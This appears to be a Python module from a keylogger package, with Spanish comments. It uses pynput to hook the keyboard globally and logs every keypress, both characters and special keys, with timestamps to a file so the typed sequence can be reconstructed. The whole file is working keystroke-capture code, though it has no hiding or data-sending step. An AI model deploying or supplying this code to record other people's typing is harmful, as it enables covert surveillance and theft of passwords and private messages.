import logging
from pynput import keyboard
from . import config


def _configurar_log():
    logging.basicConfig(
        filename=config.LOG_FILE,
        level=logging.DEBUG,
        # Incluir timestamp en cada línea para poder reconstruir la secuencia de teclas
        format='%(asctime)s: %(message)s'
    )


def on_press(key):
    """Callback que registra cada pulsación de tecla en el archivo de log."""
    try:
        # key.char devuelve el carácter imprimible (letras, números, símbolos)
        logging.info(f'Tecla: {key.char}')
    except AttributeError:
        # Las teclas especiales (Shift, Enter, F1...) no tienen .char, se loguean por nombre
        logging.info(f'Tecla especial: {key}')


def iniciar_captura():
    """Configura el logger e inicia el listener de teclado (bloqueante)."""
    _configurar_log()
    # Listener.join() bloquea el hilo principal hasta que el listener se detenga
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()
